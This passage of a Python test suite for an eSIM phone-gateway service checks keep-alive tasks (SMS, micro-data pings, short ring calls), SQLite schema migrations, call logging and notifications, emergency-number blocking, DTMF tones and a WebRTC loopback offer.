        task = self._create(auth, keep_iccid=None).json()["task"]
        assert auth.post(f"/api/v1/keepalive/{task['id']}/run").status_code == 200
        assert agent.commands_of("enable_profile") == []
        assert len(agent.commands_of("micro_data_ping")) == 1

    def test_run_blocked_while_sim_lock_held(self, auth, agent):
        """A micro-data run mutates the SIM, so the lock guard applies."""
        task = self._create(auth).json()["task"]
        lock = auth.app.state.hub.sim_lock
        lock._locked = True  # noqa: SLF001 - make it look busy to the route
        try:
            res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        finally:
            lock._locked = False  # noqa: SLF001
        assert res.status_code == 409
        assert res.json()["code"] == "SIM_BUSY"

    def test_scheduled_run_uses_scheduled_audit_action(self, auth, agent):
        task = self._create(auth).json()["task"]
        ka = auth.app.state.keepalive
        summary = auth.portal.call(lambda: ka.execute(task["id"], trigger="scheduled"))
        assert summary["status"] == "ok"
        actions = [e["action"] for e in auth.get("/api/v1/audit?category=keepalive").json()["events"]]
        assert "scheduled_run" in actions

    # ------------------------------------------------------------------ edit
    def test_patch_updates_ping_url_and_slot(self, auth, agent):
        task = self._create(auth).json()["task"]
        res = auth.patch(f"/api/v1/keepalive/{task['id']}", json={
            "ping_url": "https://example.net/204", "slot_index": 1, "interval_days": 7,
        })
        assert res.status_code == 200, res.text
        upd = res.json()["task"]
        assert upd["ping_url"] == "https://example.net/204"
        assert upd["slot_index"] == 1 and upd["interval_days"] == 7
        # an unrelated edit keeps the stored probe URL
        again = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"name": "改名"}).json()["task"]
        assert again["ping_url"] == "https://example.net/204"
        assert auth.patch(f"/api/v1/keepalive/{task['id']}",
                          json={"ping_url": "ftp://x"}).status_code == 422

    def test_switch_micro_data_to_sms_requires_recipient(self, auth):
        task = self._create(auth).json()["task"]
        assert auth.patch(f"/api/v1/keepalive/{task['id']}",
                          json={"task_type": "sms"}).status_code == 422
        ok = auth.patch(f"/api/v1/keepalive/{task['id']}", json={
            "task_type": "sms", "to": "+85290000000", "message": "keepalive",
        })
        assert ok.status_code == 200, ok.text
        t = ok.json()["task"]
        assert t["task_type"] == "sms" and t["ping_url"] is None
        # the sms payload survives a round-trip back to micro_data
        back = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"task_type": "micro_data"})
        assert back.status_code == 200, back.text
        assert back.json()["task"]["ping_url"] == PING_URL
        assert back.json()["task"]["to"] == "+85290000000"

    def test_delete(self, auth):
        task = self._create(auth).json()["task"]
        assert auth.delete(f"/api/v1/keepalive/{task['id']}").status_code == 200
        assert auth.get("/api/v1/keepalive").json()["tasks"] == []


class TestKeepaliveCall:
    def _create(self, auth, **over):
        payload = {
            "task_type": "call", "name": "短拨号保号",
            "interval_days": 30, "slot_index": 0,
            "keep_iccid": "8901260000000000002",
            "to": DIAL_TO, "ring_secs": 8,
        }
        payload.update(over)
        return auth.post("/api/v1/keepalive", json=payload)

    # ------------------------------------------------------------- creation
    def test_create_defaults(self, auth):
        task = self._create(auth).json()["task"]
        assert task["task_type"] == "call"
        assert task["ring_secs"] == 8               # protocol default
        assert task["to"] == DIAL_TO
        assert task["slot_index"] == 0
        assert task["message"] == "" and task["ping_url"] is None

    def test_ring_secs_bounds(self, auth):
        assert self._create(auth, ring_secs=3).status_code == 200
        assert self._create(auth, ring_secs=30).status_code == 200
        assert self._create(auth, ring_secs=2).status_code == 422
        assert self._create(auth, ring_secs=31).status_code == 422

    def test_to_is_required(self, auth):
        assert self._create(auth, to="").status_code == 422
        assert self._create(auth, to="   ").status_code == 422

    # ------------------------------------------------------------- execution
    def test_manual_run_dials_hangs_up_and_restores(self, auth, agent):
        agent.clear_commands()
        task = self._create(auth, ring_secs=5).json()["task"]
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 200, res.text
        run = res.json()["run"]
        assert run["status"] == "ok" and run["error"] is None
        types = [c["type"] for c in agent.commands]
        assert types == ["list_profiles", "enable_profile", "dial_hangup", "enable_profile"], types
        enables = [c["payload"]["iccid"] for c in agent.commands_of("enable_profile")]
        assert enables == ["8901260000000000002", "8901260000000000001"]
        dial = agent.commands_of("dial_hangup")[0]["payload"]
        assert dial == {"slot_index": 0, "to": DIAL_TO, "ring_secs": 5}
        assert f"短拨号振铃完成: {DIAL_TO} (5s, hung_up=True)" in run["detail"]
        row = auth.get("/api/v1/keepalive").json()["tasks"][0]
        assert row["run_count"] == 1 and row["last_status"] == "ok"
        audit = auth.get("/api/v1/audit?category=keepalive").json()["events"]
        assert any(e["action"] == "run" and e["status"] == "ok"
                   and "短拨号振铃已完成" in e["message"] for e in audit)

    def test_call_denied_is_translated(self, auth, agent):
        task = self._create(auth).json()["task"]
        agent.fail_next["dial_hangup"] = ("no CALL_PHONE", "CALL_DENIED")
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 502
        assert "no CALL_PHONE" in res.json()["error"]
        row = auth.get("/api/v1/keepalive").json()["tasks"][0]
        assert row["last_status"] == "failed"

    def test_failed_restore_is_reported(self, auth, agent):
        task = self._create(auth).json()["task"]
        original = agent._cmd_enable_profile

        def flaky(payload):
            if payload["iccid"] == "8901260000000000001":
                raise AssertionError("modem busy")
            return original(payload)

        agent._cmd_enable_profile = flaky
        res = auth.post(f"/api/v1/keepalive/{task['id']}/run")
        assert res.status_code == 200
        run = res.json()["run"]
        assert any("恢复原配置失败" in line for line in run["detail"])
        assert "停留在保号卡" in run["error"]

    def test_scheduled_run_notifies_success(self, auth, agent, mock_http):
        auth.post("/api/v1/notifications", json={
            "name": "hook", "kind": "webhook", "config": {"url": "https://hooks.example.com/call"},
        })
        task = self._create(auth).json()["task"]
        ka = auth.app.state.keepalive
        summary = auth.portal.call(lambda: ka.execute(task["id"], trigger="scheduled"))
        assert summary["status"] == "ok"
        assert len(mock_http) == 1
        assert "短拨号保号成功" in mock_http[0]["json"]["title"]
        assert DIAL_TO in mock_http[0]["json"]["body"]

    # ------------------------------------------------------------------ edit
    def test_patch_ring_secs_and_to(self, auth):
        task = self._create(auth).json()["task"]
        upd = auth.patch(f"/api/v1/keepalive/{task['id']}",
                         json={"ring_secs": 20, "to": "+8613800000000"})
        assert upd.status_code == 200, upd.text
        assert upd.json()["task"]["ring_secs"] == 20
        assert upd.json()["task"]["to"] == "+8613800000000"
        assert auth.patch(f"/api/v1/keepalive/{task['id']}",
                          json={"ring_secs": 99}).status_code == 422
        # clearing the dial target is rejected, not silently kept half-edited
        assert auth.patch(f"/api/v1/keepalive/{task['id']}",
                          json={"to": "  "}).status_code == 422

    def test_bare_enabled_flip_keeps_to(self, auth):
        task = self._create(auth).json()["task"]
        upd = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"enabled": False}).json()["task"]
        assert upd["to"] == DIAL_TO and upd["ring_secs"] == 8

    def test_switch_call_to_micro_data_drops_the_number_from_payload(self, auth):
        task = self._create(auth).json()["task"]
        res = auth.patch(f"/api/v1/keepalive/{task['id']}", json={"task_type": "micro_data"})
        assert res.status_code == 200, res.text
        t = res.json()["task"]
        assert t["task_type"] == "micro_data"
        assert t["ping_url"] == PING_URL and t["ring_secs"] is None


class TestActionConfigColumn:
    """`action_config` is what keeps the schema future-proof."""

    def test_micro_data_config_shape(self, client, auth):
        task = client.post("/api/v1/keepalive", json={
            "task_type": "micro_data", "interval_days": 30,
            "keep_iccid": "8901260000000000002",
        }).json()["task"]
        row = client.app.state.db.query_one(
            "SELECT action_config FROM keepalive_tasks WHERE id = ?", (task["id"],)
        )
        cfg = json.loads(row["action_config"])
        assert cfg == {"url": PING_URL, "timeout_ms": 20000}

    def test_call_config_shape(self, client, auth):
        task = client.post("/api/v1/keepalive", json={
            "task_type": "call", "interval_days": 30, "to": DIAL_TO,
        }).json()["task"]
        row = client.app.state.db.query_one(
            "SELECT action_config, to_address FROM keepalive_tasks WHERE id = ?", (task["id"],)
        )
        assert json.loads(row["action_config"]) == {"ring_secs": 8}
        assert row["to_address"] == DIAL_TO          # the number stays in its own column

    def test_sms_and_reminder_have_no_config(self, client, auth):
        sms = client.post("/api/v1/keepalive", json={
            "interval_days": 7, "to": "+85290000000", "message": "keepalive",
        }).json()["task"]
        rem = client.post("/api/v1/keepalive", json={
            "task_type": "reminder", "interval_days": 7, "message": "guide",
        }).json()["task"]
        rows = client.app.state.db.query(
            "SELECT id, action_config FROM keepalive_tasks ORDER BY id")
        assert {r["id"]: r["action_config"] for r in rows} == {sms["id"]: None, rem["id"]: None}

    def test_corrupt_action_config_degrades_to_defaults(self, client, auth):
        task = client.post("/api/v1/keepalive", json={
            "task_type": "micro_data", "interval_days": 30,
        }).json()["task"]
        client.app.state.db.execute(
            "UPDATE keepalive_tasks SET action_config = 'not json' WHERE id = ?", (task["id"],)
        )
        listed = client.get("/api/v1/keepalive").json()["tasks"][0]
        assert listed["ping_url"] == PING_URL


class TestKeepaliveV4Migration:
    """v3 → v4: one idempotent ALTER TABLE, zero data loss."""

    #: A faithful copy of the live v3 database *schema* (the part that matters).
    _V3_KEEPALIVE_TASKS = """
        CREATE TABLE keepalive_tasks (
            id                  INTEGER PRIMARY KEY AUTOINCREMENT,
            name                TEXT NOT NULL,
            enabled             INTEGER NOT NULL DEFAULT 1,
            interval_ms         INTEGER NOT NULL,
            task_type           TEXT NOT NULL DEFAULT 'sms',
            sim_label           TEXT,
            channel_ids         TEXT,
            slot_index          INTEGER DEFAULT 0,
            se_index            INTEGER,
            iccid               TEXT,
            keep_iccid          TEXT,
            to_address          TEXT NOT NULL DEFAULT '',
            message             TEXT NOT NULL,
            restore_previous    INTEGER NOT NULL DEFAULT 1,
            last_run_at         INTEGER,
            last_status         TEXT,
            last_error          TEXT,
            next_run_at         INTEGER,
            run_count           INTEGER NOT NULL DEFAULT 0,
            created_at          INTEGER NOT NULL,
            updated_at          INTEGER NOT NULL
        );
    """

    @staticmethod
    def _v3_db(path):
        import sqlite3

        conn = sqlite3.connect(str(path))
        conn.executescript(
            "CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT NOT NULL);"
            + TestKeepaliveV4Migration._V3_KEEPALIVE_TASKS
            + """
            CREATE TABLE keepalive_runs (
                id INTEGER PRIMARY KEY AUTOINCREMENT, task_id INTEGER NOT NULL,
                started_at INTEGER NOT NULL, finished_at INTEGER, status TEXT NOT NULL,
                trigger TEXT NOT NULL DEFAULT 'manual', detail TEXT, error TEXT
            );
            CREATE TABLE notification_channels (
                id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL, kind TEXT NOT NULL,
                config TEXT NOT NULL DEFAULT '{}', enabled INTEGER NOT NULL DEFAULT 1,
                last_status TEXT, last_error TEXT, last_sent_at INTEGER,
                created_at INTEGER NOT NULL, updated_at INTEGER NOT NULL
            );
            INSERT INTO meta VALUES ('schema_version', '3');
            """
        )
        conn.execute(
            "INSERT INTO keepalive_tasks(name, enabled, interval_ms, task_type, sim_label,"
            " channel_ids, slot_index, keep_iccid, to_address, message, restore_previous,"
            " last_run_at, last_status, next_run_at, run_count, created_at, updated_at)"
            " VALUES ('英国 Giffgaff 提醒', 1, 15552000000, 'reminder', 'Giffgaff', '[2]',"
            " NULL, NULL, '', '1. 充值', 1, 1700000000000, 'ok', 1715552000000, 4, 1, 2)"
        )
        conn.execute(
            "INSERT INTO keepalive_tasks(name, enabled, interval_ms, task_type, slot_index,"
            " keep_iccid, to_address, message, restore_previous, run_count, created_at, updated_at)"
            " VALUES ('香港卡保号', 1, 604800000, 'sms', 0, '8901400000000000003',"
            " '+85290000000', 'keepalive', 1, 9, 3, 4)"
        )
        conn.execute(
            "INSERT INTO keepalive_runs(task_id, started_at, finished_at, status, trigger)"
            " VALUES (2, 1700000000000, 1700000001000, 'ok', 'scheduled')"
        )
        conn.commit()
        conn.close()

    def test_v3_copy_is_migrated_to_v4(self, tmp_path):
        import shutil
        import sqlite3

        from app.db import SCHEMA_VERSION, Database

        path = tmp_path / "v3.db"
        self._v3_db(path)
        copy_path = tmp_path / "v3-copy.db"
        shutil.copyfile(path, copy_path)

        db = Database(path)
        db.connect()
        try:
            assert SCHEMA_VERSION == 7
            assert db.scalar("SELECT value FROM meta WHERE key='schema_version'") == "7"
            cols = {r["name"]: r for r in db.query("PRAGMA table_info(keepalive_tasks)")}
            assert "action_config" in cols
            assert cols["action_config"]["notnull"] == 0          # nullable
            assert cols["action_config"]["dflt_value"] is None    # NULL by default
            rows = db.query("SELECT * FROM keepalive_tasks ORDER BY id")
            assert len(rows) == 2
            # every pre-existing value survives, and legacy rows read as "no config"
            assert rows[0]["name"] == "英国 Giffgaff 提醒"
            assert rows[0]["task_type"] == "reminder" and rows[0]["channel_ids"] == "[2]"
            assert rows[0]["interval_ms"] == 15_552_000_000
            assert rows[1]["to_address"] == "+85290000000"
            assert rows[1]["keep_iccid"] == "8901400000000000003"
            assert rows[1]["run_count"] == 9
            assert [r["action_config"] for r in rows] == [None, None]
            assert db.scalar("SELECT COUNT(*) FROM keepalive_runs") == 1
            assert db.scalar("PRAGMA integrity_check") == "ok"
            assert db.migration_notes["previous_version"] == 3
            assert db.migration_notes["keepalive_v4_added"] == ["action_config"]
            assert db.migration_notes["keepalive_v3_added"] == []   # already v3
        finally:
            db.close()

        # reopening a v4 database is a no-op (no duplicate column, no rerun)
        db2 = Database(path)
        db2.connect()
        try:
            assert db2.migration_notes["keepalive_v4_added"] == []
            names = [r["name"] for r in db2.query("PRAGMA table_info(keepalive_tasks)")]
            assert names.count("action_config") == 1
            assert db2.scalar("SELECT COUNT(*) FROM keepalive_tasks") == 2
        finally:
            db2.close()

        # a copy migrates independently to the same place
        db3 = Database(copy_path)
        db3.connect()
        try:
            assert db3.scalar("SELECT value FROM meta WHERE key='schema_version'") == "7"
            assert db3.scalar("SELECT COUNT(*) FROM keepalive_tasks") == 2
        finally:
            db3.close()

    def test_partially_migrated_v4_is_completed(self, tmp_path):
        """Half-applied migration (v3 label, column missing) finishes cleanly."""
        import sqlite3

        from app.db import Database

        path = tmp_path / "half4.db"
        self._v3_db(path)
        conn = sqlite3.connect(str(path))
        conn.execute("ALTER TABLE keepalive_tasks ADD COLUMN action_config TEXT")
        conn.commit()
        conn.close()
        db = Database(path)
        db.connect()
        try:
            assert db.migration_notes["keepalive_v4_added"] == []
            assert db.scalar("SELECT COUNT(*) FROM keepalive_tasks") == 2
        finally:
            db.close()

    def test_v2_database_jumps_straight_to_v4(self, tmp_path):
        from app.db import SCHEMA_VERSION, Database

        path = tmp_path / "v2.db"
        TestKeepaliveV3Migration._v2_db(path)
        db = Database(path)
        db.connect()
        try:
            assert SCHEMA_VERSION == 7
            cols = {r["name"] for r in db.query("PRAGMA table_info(keepalive_tasks)")}
            assert {"task_type", "sim_label", "channel_ids", "action_config"} <= cols
            # the single post-rebuild probe reports "already present" because
            # CREATE TABLE already used the v4 ``_SCHEMA``
            assert db.migration_notes["keepalive_v3_added"] != []
            assert db.migration_notes["keepalive_v4_added"] == []
            assert db.scalar("SELECT COUNT(*) FROM keepalive_tasks") == 2
        finally:
            db.close()

    def test_migrated_v3_task_runs_with_the_new_engine(self, tmp_path):
        """Old rows become usable micro_data / call tasks after the upgrade."""
        from starlette.testclient import TestClient

        from app.main import create_app

        path = tmp_path / "legacy3.db"
        self._v3_db(path)
        app = create_app(
            data_dir=str(tmp_path / "d"), db_path=str(path),
            admin_password=ADMIN_PW, agent_token=AGENT_TOKEN,
            enable_scheduler=False, testing=True,
        )
        with TestClient(app) as c:
            c.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            tasks = c.get("/api/v1/keepalive").json()["tasks"]
            sms = [t for t in tasks if t["task_type"] == "sms"][0]
            assert sms["ping_url"] is None and sms["ring_secs"] is None
            # turn the legacy sms task into a call task
            upd = c.patch(f"/api/v1/keepalive/{sms['id']}", json={
                "task_type": "call", "ring_secs": 12, "to": DIAL_TO,
            }).json()["task"]
            assert upd["task_type"] == "call" and upd["ring_secs"] == 12
            row = app.state.db.query_one(
                "SELECT action_config FROM keepalive_tasks WHERE id = ?", (sms["id"],))
            assert json.loads(row["action_config"]) == {"ring_secs": 12}


class TestKeepalivePhase2AUi:
    """Static checks for the four-type keep-alive dialog (no browser in CI)."""

    def test_type_picker_has_all_four_options(self, client):
        js = client.get("/static/app.js").text
        for label in (
            "仅通知提醒（不绑定当前手机 eSIM，自定义操作指南）",
            "自动切卡发短信保号",
            "自动切卡微流量保号（蜂窝 HTTPS HEAD）",
            "自动切卡短拨号振铃保号（响铃后自动挂断）",
        ):
            assert label in js, label
        # order matters: reminder first, call last
        order = [js.index(lbl) for lbl in (
            "仅通知提醒（不绑定当前手机 eSIM，自定义操作指南）",
            "自动切卡发短信保号",
            "自动切卡微流量保号（蜂窝 HTTPS HEAD）",
            "自动切卡短拨号振铃保号（响铃后自动挂断）",
        )]
        assert order == sorted(order)

    def test_micro_data_fields_and_hint(self, client):
        js = client.get("/static/app.js").text
        assert 'name: "ping_url"' in js
        assert "探测 URL（HTTPS HEAD）" in js
        assert "https://connectivitycheck.gstatic.com/generate_204" in js
        assert "需要手机开启移动数据（漫游卡需开数据漫游），单次约 3–6 KB" in js
        assert 'label: "执行后切回原配置"' in js

    def test_call_fields_and_hint(self, client):
        js = client.get("/static/app.js").text
        assert 'name: "ring_secs"' in js
        assert 'label: "拨打号码"' in js
        assert "响铃秒数" in js and "默认 8 秒，范围 3–30 秒" in js
        assert "需在手机端授予拨号与挂断权限" in js

    def test_badges_and_prompts_for_four_types(self, client):
        js = client.get("/static/app.js").text
        assert 'class="chip vowifi">仅提醒' in js
        assert 'class="chip">自动发短信' in js
        assert 'class="chip">微流量' in js
        assert 'class="chip">短拨号' in js
        for prompt in (
            "立即发送一次保号提醒通知？",
            "立即执行一次保号？（会切换 eSIM、发送短信并可能切回）",
            "立即执行一次微流量保号？",
            "立即执行一次短拨号保号？",
        ):
            assert prompt in js, prompt
        assert "振铃" in js and "微流量" in js  # subtitles

    def test_previous_labels_survive(self, client):
        """Existing tests/behaviour must not regress."""
        js = client.get("/static/app.js").text
        assert "立即提醒" in js and "保号操作指南 / 提示内容" in js
        assert "不绑定手机卡槽" in js and "全部保号渠道" in js
        assert "ka-guide-body" in js

    def test_payloads_are_type_specific(self, client):
        js = client.get("/static/app.js").text
        # reminder sends a guide, micro_data a URL, call the number + ring time
        assert "body.ping_url = String(values.ping_url" in js
        assert "body.ring_secs = Number(values.ring_secs" in js
        assert "body.slot_index = Number(values.slot_index)" in js


# ===========================================================================
# Phase 2B — Voice Call Control, Audio Bridge, WebRTC & Call Logs
# ===========================================================================
class TestSchemaV5Migration:
    """v4 → v5: additive ``call_logs`` table, zero data loss."""

    def test_v4_migration_and_live_db_temp_copy(self, tmp_path):
        import sqlite3
        from pathlib import Path

        from app.db import SCHEMA_VERSION, Database

        # 1. Synthetic v4 database
        v4_path = tmp_path / "v4.db"
        conn = sqlite3.connect(str(v4_path))
        conn.executescript(
            "CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT NOT NULL);"
            + TestKeepaliveV4Migration._V3_KEEPALIVE_TASKS.replace(
                "updated_at          INTEGER NOT NULL",
                "updated_at          INTEGER NOT NULL,\n            action_config       TEXT",
            )
            + """
            CREATE TABLE keepalive_runs (
                id INTEGER PRIMARY KEY AUTOINCREMENT, task_id INTEGER NOT NULL,
                started_at INTEGER NOT NULL, finished_at INTEGER, status TEXT NOT NULL,
                trigger TEXT NOT NULL DEFAULT 'manual', detail TEXT, error TEXT
            );
            CREATE TABLE notification_channels (
                id INTEGER PRIMARY KEY AUTOINCREMENT, name TEXT NOT NULL, kind TEXT NOT NULL,
                config TEXT NOT NULL DEFAULT '{}', enabled INTEGER NOT NULL DEFAULT 1,
                last_status TEXT, last_error TEXT, last_sent_at INTEGER,
                created_at INTEGER NOT NULL, updated_at INTEGER NOT NULL
            );
            INSERT INTO meta VALUES ('schema_version', '4');
            INSERT INTO keepalive_tasks(name, enabled, interval_ms, task_type, slot_index,
                to_address, message, restore_previous, run_count, created_at, updated_at, action_config)
                VALUES ('v4 call', 1, 86400000, 'call', 0, '+441234', '', 1, 2, 1, 2, '{"ring_secs":8}');
            """
        )
        conn.commit()
        conn.close()

        db = Database(v4_path)
        db.connect()
        try:
            assert SCHEMA_VERSION == 7
            assert db.scalar("SELECT value FROM meta WHERE key='schema_version'") == "7"
            assert db.migration_notes["previous_version"] == 4
            assert db.migration_notes["call_logs_created"] is True
            assert db.scalar("SELECT COUNT(*) FROM keepalive_tasks") == 1
            assert db.scalar("PRAGMA integrity_check") == "ok"
            cols = {r["name"] for r in db.query("PRAGMA table_info(call_logs)")}
            assert {"direction", "number", "slot_index", "sub_id", "status", "started_at", "answered_at", "ended_at", "duration_sec"} <= cols
        finally:
            db.close()

        # Re-open is idempotent
        db2 = Database(v4_path)
        db2.connect()
        try:
            assert db2.migration_notes["call_logs_created"] is False
        finally:
            db2.close()

        # 2. If live data/gateway.db exists, test migrating an isolated temp backup (read-only on live!)
        live_db = Path("data/gateway.db")
        if live_db.exists():
            temp_copy = tmp_path / "live_copy.db"
            src = sqlite3.connect(f"file:{live_db}?mode=ro", uri=True)
            dst = sqlite3.connect(str(temp_copy))
            try:
                src.backup(dst)
            finally:
                dst.close()
                src.close()
            migrated = Database(temp_copy)
            migrated.connect()
            try:
                assert migrated.scalar("SELECT value FROM meta WHERE key='schema_version'") == "7"
                assert migrated.scalar("PRAGMA integrity_check") == "ok"
                assert migrated.query_one("SELECT name FROM sqlite_master WHERE type='table' AND name='call_logs'")
            finally:
                migrated.close()


class TestCallLifecycleAndAlerts:
    def test_incoming_call_answered_and_ended_computes_duration(self, auth, agent, mock_http):
        auth.post("/api/v1/notifications", json={
            "name": "hook", "kind": "webhook", "config": {"url": "https://hooks.example.com/call"},
        })
        t0 = int(time.time() * 1000) - 10_000
        with auth.websocket_connect("/ws/ui") as ui:
            ui.receive_json()  # initial status
            agent.send_call_state("ringing", number="+15559990000", slot_index=None, sub_id=5, direction="in", started_at=t0)
            # UI receives call_state with slot resolved to 1 (sub_id=5)
            seen = []
            assert _wait(lambda: (seen.append(ui.receive_json()), any(e["type"] == "call_state" and e["payload"]["state"] == "ringing" for e in seen))[-1], timeout=5)
            # Notification dispatched for incoming ringing call
            assert _wait(lambda: len(mock_http) == 1, timeout=5), mock_http
            assert "+15559990000" in mock_http[0]["json"]["title"]
            assert "卡槽2" in mock_http[0]["json"]["body"]

            # Repeated ringing update for same call must not send a second notification
            agent.send_call_state("ringing", number="+15559990000", slot_index=1, sub_id=5, direction="in", started_at=t0)
            time.sleep(0.15)
            assert len(mock_http) == 1

            st = auth.get("/api/v1/calls/status").json()
            assert st["call"]["state"] == "ringing"
            assert st["call"]["slot_index"] == 1
            assert st["call"]["number"] == "+15559990000"

            # Answered → offhook
            agent.send_call_state("offhook", number="", slot_index=None, sub_id=None, direction="unknown")
            assert _wait(lambda: auth.get("/api/v1/calls/status").json()["call"]["state"] == "offhook")
            st_off = auth.get("/api/v1/calls/status").json()["call"]
            assert st_off["number"] == "+15559990000"  # inherited from ringing
            assert st_off["slot_index"] == 1
            assert st_off["answered_at"] is not None

            # Backdate answered_at slightly so duration_sec > 0 deterministically
            auth.app.state.calls._call["answered_at"] = int(time.time() * 1000) - 5000
            agent.send_call_state("idle", number="", slot_index=None, sub_id=None, direction="unknown")
            assert _wait(lambda: auth.get("/api/v1/calls/status").json()["call"]["state"] == "idle")

        logs = auth.get("/api/v1/calls/logs").json()
        assert logs["total"] == 1
        row = logs["logs"][0]
        assert row["status"] == "ended"
        assert row["direction"] == "in"
        assert row["number"] == "+15559990000"
        assert row["slot_index"] == 1
        assert row["duration_sec"] >= 4

    def test_ringing_to_idle_marks_missed_and_respects_notify_call_mute(self, auth, agent, mock_http):
        # Muted channel for calls
        auth.post("/api/v1/notifications", json={
            "name": "muted-call", "kind": "webhook",
            "config": {"url": "https://hooks.example.com/muted", "notify_call": False},
        })
        agent.send_call_state("ringing", number="+85212345678", slot_index=0, sub_id=2, direction="in")
        assert _wait(lambda: auth.get("/api/v1/calls/status").json()["call"]["state"] == "ringing")
        time.sleep(0.2)
        assert mock_http == []
        agent.send_call_state("idle", number="", slot_index=None, sub_id=None, direction="unknown")
        assert _wait(lambda: auth.get("/api/v1/calls/status").json()["call"]["state"] == "idle")
        logs = auth.get("/api/v1/calls/logs").json()["logs"]
        assert len(logs) == 1
        assert logs[0]["status"] == "missed"
        assert logs[0]["duration_sec"] == 0


class TestCallControlAndAudioBridge:
    def test_dial_answer_hangup_rpcs_and_audit(self, auth, agent):
        agent.clear_commands()
        r_dial = auth.post("/api/v1/calls/dial", json={"slot_index": 1, "to": "+15550001234"})
        assert r_dial.status_code == 200, r_dial.text
        assert r_dial.json()["data"]["dialed"] is True
        assert agent.commands_of("call_dial")[0]["payload"] == {"slot_index": 1, "to": "+15550001234"}

        r_ans = auth.post("/api/v1/calls/answer")
        assert r_ans.status_code == 200, r_ans.text
        assert r_ans.json()["data"]["answered"] is True
        assert len(agent.commands_of("call_answer")) == 1

        r_hang = auth.post("/api/v1/calls/hangup")
        assert r_hang.status_code == 200, r_hang.text
        assert r_hang.json()["data"]["hung_up"] is True
        assert len(agent.commands_of("call_hangup")) == 1

        audit = auth.get("/api/v1/audit?category=call").json()["events"]
        actions = [e["action"] for e in audit]
        assert {"call_dial", "call_answer", "call_hangup"} <= set(actions)

    def test_emergency_blocked_and_offline_errors(self, auth, client):
        # Offline agent → 503
        res_off = auth.post("/api/v1/calls/dial", json={"slot_index": 0, "to": "+1555"})
        assert res_off.status_code == 503
        assert res_off.json()["code"] == "AGENT_OFFLINE"

        # Agent rejects emergency number
        with client.websocket_connect(f"/ws/agent?token={AGENT_TOKEN}") as ws:
            mock = MockAgent(ws).start()
            assert _wait(lambda: client.get("/api/v1/health").json()["agent_online"])
            mock.fail_next["call_dial"] = ("Emergency numbers blocked", "EMERGENCY_BLOCKED")
            res_em = auth.post("/api/v1/calls/dial", json={"slot_index": 0, "to": "911"})
            assert res_em.status_code == 502
            assert res_em.json()["code"] == "EMERGENCY_BLOCKED"
            assert "紧急" in res_em.json()["error"]
            mock.stop()

    def test_devices_and_config_persistence(self, tmp_path):
        app1 = create_app(
            data_dir=str(tmp_path / "calls_cfg"), admin_password=ADMIN_PW,
            agent_token=AGENT_TOKEN, enable_scheduler=False, testing=True,
        )
        with TestClient(app1) as c1:
            c1.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            devs = c1.get("/api/v1/calls/devices")
            assert devs.status_code == 200
            dbody = devs.json()
            assert dbody["ok"] is True
            assert isinstance(dbody["inputs"], list) and isinstance(dbody["outputs"], list)
            assert "pipewire_telephony_available" in dbody

            cfg_res = c1.post("/api/v1/calls/config", json={
                "audio_backend": "loopback",
                "input_device": "MicTest",
                "output_device": "SpkTest",
            })
            assert cfg_res.status_code == 200, cfg_res.text
            assert cfg_res.json()["audio"]["backend"] == "loopback"
            assert cfg_res.json()["audio"]["input_device"] == "MicTest"

        # Restart and verify config persisted in SQLite meta
        app2 = create_app(
            data_dir=str(tmp_path / "calls_cfg"), admin_password=ADMIN_PW,
            agent_token=AGENT_TOKEN, enable_scheduler=False, testing=True,
        )
        with TestClient(app2) as c2:
            c2.post("/api/v1/auth/login", json={"password": ADMIN_PW})
            st = c2.get("/api/v1/calls/status").json()
            assert st["audio"]["backend"] == "loopback"
            assert st["audio"]["input_device"] == "MicTest"
            assert st["audio"]["output_device"] == "SpkTest"

    def test_dtmf_synthesis_and_loopback_injection(self, auth):
        import numpy as np
        from app.audio_bridge import SAMPLE_RATE, generate_dtmf_pcm

        # Valid DTMF tone is 140ms int16 mono PCM (2240 samples = 4480 bytes)
        pcm = generate_dtmf_pcm("5")
        assert len(pcm) == int(SAMPLE_RATE * 0.140) * 2
        samples = np.frombuffer(pcm, dtype="<i2")
        assert int(np.max(np.abs(samples))) > 1000

        # Invalid digit rejected
        assert auth.post("/api/v1/calls/dtmf", json={"digit": "Z"}).status_code == 422
        assert auth.post("/api/v1/calls/dtmf", json={"digit": "12"}).status_code == 422

        # Switch to loopback and inject DTMF
        assert auth.post("/api/v1/calls/config", json={"audio_backend": "loopback"}).status_code == 200
        res = auth.post("/api/v1/calls/dtmf", json={"digit": "#"})
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["ok"] is True and body["digit"] == "#"
        assert body["frames"] == 7 and body["duration_ms"] == 140
        # Bridge downlink yields the 7 DTMF frames before returning to loopback ring
        bridge = auth.app.state.calls.bridge
        dtmf_frames = [bridge.read_downlink_frame() for _ in range(7)]
        assert all(len(f) == 640 for f in dtmf_frames)
        assert any(any(b != 0 for b in f) for f in dtmf_frames)

    def test_webrtc_offer_answer_and_teardown_against_loopback(self, auth):
        from fractions import Fraction
        import av
        import numpy as np
        from aiortc import MediaStreamTrack, RTCPeerConnection, RTCSessionDescription

        assert auth.post("/api/v1/calls/config", json={"audio_backend": "loopback"}).status_code == 200

        class ClientDummyTrack(MediaStreamTrack):
            kind = "audio"

            def __init__(self):
                super().__init__()
                self.pts = 0

            async def recv(self):
                await asyncio.sleep(0.02)
                arr = np.zeros((1, 320), dtype=np.int16)
                frame = av.AudioFrame.from_ndarray(arr, format="s16", layout="mono")
                frame.sample_rate = 16000
                frame.pts = self.pts
                frame.time_base = Fraction(1, 16000)
                self.pts += 320
                return frame

        async def make_offer():
            pc = RTCPeerConnection()
            pc.addTrack(ClientDummyTrack())
            offer = await pc.createOffer()
            await pc.setLocalDescription(offer)
            return pc, pc.localDescription.sdp, pc.localDescription.type

        pc_client, offer_sdp, offer_type = auth.portal.call(make_offer)
        try:
            res = auth.post("/api/v1/calls/offer", json={"sdp": offer_sdp, "type": offer_type})
            assert res.status_code == 200, res.text
            body = res.json()
            assert body["ok"] is True
